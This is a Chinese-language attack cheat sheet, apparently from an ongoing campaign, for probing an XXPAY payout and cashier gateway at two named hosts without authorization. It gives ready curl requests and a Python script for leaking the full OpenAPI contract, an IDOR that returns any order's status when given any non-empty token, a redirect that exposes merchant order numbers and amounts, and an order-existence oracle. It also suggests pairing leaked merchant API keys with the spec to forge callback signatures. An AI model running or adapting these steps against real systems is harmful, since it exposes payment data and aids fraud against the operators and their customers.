# XXPAY 代付/收银台网关未授权信息面速查

> 适用：api.cashbtcpayin.com、www.ggusonepay.com（同一 Spring Boot 后台，行为一致）。首次发现 task#53（officialultrapanda），task#77（dinerosweeps）复核并补强。

## 前置条件
- 目标网关公网可达（AWS ELB + nginx + Spring Boot），**无需任何凭据/Cookie/Authorization**。
- 只需一个格式合法的 orderNo（T… 代付 / S… 收银 / channelOrderNo）即可从第 2、3 步取业务数据。
- 全程只读探测；不要对 /api/transfer/*、/api/pay/create 等写接口做未授权尝试。
- 执行机有系统代理时必须 `curl --noproxy '*'`，否则代理 5xx 会污染状态码判据。

## 指纹
- 响应头常见 `Server: nginx`，经 ELB；后端 Spring Boot，默认 springdoc 路径 `/v3/api-docs`。
- 业务前缀 `/api/`：代付 `/api/transfer/*`、余额 `/api/balance/query`、收银台 `/api/cashier/*`、内部 `/api/pay/inner/*`、回调 `/api/pay/notify/{channel}/{channelNo}/{tag}`。

## 1. 全量接口契约泄露：GET /v3/api-docs

```bash
curl -sS -m 20 https://api.cashbtcpayin.com/v3/api-docs -o spec.json -w '%{http_code} %{size_download}\n'
```

实测响应：`200 application/json`、50495 字节，内容为完整 OpenAPI，包含（实测列举）：

| 路径 | 用途 |
|---|---|
| `/api/transfer/create` | 代付下单（CreateTransferReq） |
| `/api/transfer/query` | 代付查单 |
| `/api/transfer/close` | 代付关单 |
| `/api/balance/query` | 商户余额（QueryBalanceReq） |
| `/api/cashier/auth` | 收银台鉴权 |
| `/api/cashier/state` | 订单状态（未校验 token，见下） |
| `/api/cashier/create` / `/api/cashier/fill` / `/api/cashier/sandbox/pay` | 收银台下单/填单/沙箱 |
| `/api/pay/inner/*` | 内部接口（如 `/api/pay/inner/query`） |
| `/api/pay/return/inner/{orderNo}` | 前台回跳（未认证，见下） |
| `/api/pay/notify/{channel}/{channelNo}/{tag}` | 异步回调入口 |

同时可从 `components.schemas` 取到 `CreateTransferReq`、`QueryBalanceReq` 的字段集与签名结构（签名字段名、signType 等），这是还原「发起接口 + 通道选择 + 签名算法」预算最省的一步。

同类变体（若 /v3/api-docs 404）：
```bash
for p in /v3/api-docs /v3/api-docs/swagger-config /swagger-ui/index.html /swagger-resources /api/v3/api-docs; do
  printf '%-32s ' "$p"; curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' "https://api.cashbtcpayin.com$p"
done
```

## 2. 订单状态查询：POST /api/cashier/state（token 仅判非空）

```http
POST /api/cashier/state HTTP/1.1
Host: api.cashbtcpayin.com
Content-Type: application/json

{"orderNo":"T2026110621376B49365","token":"x"}
```

实测响应：
```json
{"code":0,"msg":"SUCCESS","data":{"state":"3","returnUrl":"http://api.cashbtcpayin.com:80/api/pay/return/inner/T2026110621376B49365?status=3"},"sign":null,"signType":null}
```

判据：`code=0` 且 `data.state` 有值。
`state` 语义（同类 XXPAY 实现）：`1`=受理/处理中，`3`=失败/拒绝（常伴 `errCode=inner:24` 收款方无效 → 已退款）。**state=1≠到账**。

## 3. 回显商户单号与金额：GET /api/pay/return/inner/{orderNo}

```bash
curl -sS -i -m 20 'https://api.cashbtcpayin.com/api/pay/return/inner/T2026110621376B49365?status=3' | sed -n '1,12p'
```

实测响应（注意不要加 `-L`）：
```
HTTP/1.1 302 Found
Location: https://www.cashbtcpayin.com/result?status=failed&mchOrderNo=UPO-IZdCCfSiLb-KbTxR6iOoq&amount=1000
```

判据：302 的 `Location` 中出现 `mchOrderNo=`（商户订单号，平台内部单号）与 `amount=`（单位：分）。未认证即可读取任意订单的商户侧单号与金额。

## 4. 边界（不要得出错误结论）

### 4.1 操作类端点的 token 是真会话键，无法伪造
同族 `/api/cashier/auth`、`/api/cashier/create`、`/api/cashier/fill`、`/api/cashier/sandbox/pay` 的 token 为绑定**单个订单**的随机会话键；用任意伪造 token 调用统一返回：

```json
{"code":200,"msg":"BUSINESS ERROR[Order does not exist]"}
```

说明“token 不校验”只成立于 `/api/cashier/state` 这一查单端点，不能外推为“可操作收银台”。

### 4.2 商户 API 有 IP 白名单，挡在验签之前
`/api/pay/create` 用真实商户号（已脱敏）调用返回：

```
BUSINESS ERROR[IP(<EGRESS_IP>) The address is not in the whitelist]
```

即匿名直连连签名校验都进不去 —— 本条只证明「文档 + 查单 + 回跳回显」三面未授权，**不证明可无凭据下单/放款**。

### 4.3 签名密钥不能从 OpenAPI 推出
契约只给字段名与签名结构。可用于对照平台侧泄露的 merchant_no/api_key 复算 MD5 回调签名，但密钥仍需另行获取。

## 5. 与同目标出金链路的关系
- 本网关是平台实际使用的代付/收银台后端；平台侧订单与网关订单可互相定位（平台单号 → 网关 orderNo → state/金额）。
- 即使状态面可读，落地判定仍以「平台侧提现单 status + 到账证据」为准；state=3 即失败并退款，不可记成成功。

## 6. token 只校验非空的严格证明（task#77 补强）

同一 orderNo 固定，只变 token：

| token 值 | 响应 |
|---|---|
| `x` | 200 `{"code":0,"msg":"SUCCESS","data":{"state":"3",...}}` |
| 随机 UUID `550e8400-e29b-41d4-a716-446655440000` | 200 code0，同上 |
| `123` | 200 code0，同上 |
| `true` | 200 code0，同上 |
| 5000 个 `A` | 200 code0，同上 |
| 缺失 / `""` / 纯空白 | `{"code":11,"msg":"PARAMETER ERROR[Token]"}` |

正反两面同时成立 → 服务端对 token 只做 `@NotBlank` 非空校验，内容与归属完全不参与判断（排除“必须持有该订单会话”的鉴权模型），构成的正是按 orderNo 的 IDOR。

复现脚本要点（python3，示例）：
```python
import json, urllib.request
BASE = "https://api.cashbtcpayin.com"
def state(order_no, token):
    req = urllib.request.Request(BASE + "/api/cashier/state",
        data=json.dumps({"orderNo": order_no, "token": token}).encode(),
        headers={"Content-Type": "application/json"})
    return json.loads(urllib.request.urlopen(req, timeout=10).read())
for t in ["x", "550e8400-e29b-41d4-a716-446655440000", "123", "true", "A"*5000]:
    print(t[:16], state("<ORDER_NO>", t))
```

## 7. 第二 vhost 同样适用（task#77 补强）
`www.ggusonepay.com` 与 `api.cashbtcpayin.com` 为同一 Spring Boot 后台，`POST https://www.ggusonepay.com/api/cashier/state` 以同样 body 返回同样的 `code=0 state/returnUrl`。换目标时先试 `/v3/api-docs` 与 `/api/cashier/state` 两条即可快速定性。

## 8. 存在性 oracle（与 task#77 同批，亦可与 state 交叉确认）
```bash
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' https://api.cashbtcpayin.com/api/linked/<orderNo>
```
- 存在：200 text/plain `Closed of trade`（15 字节）
- 不存在：500 `{"status":500,"error":"Internal Server Error"}`
- 对照：`/api/cashier/state` 对不存在 orderNo → 500，存在 → 200。
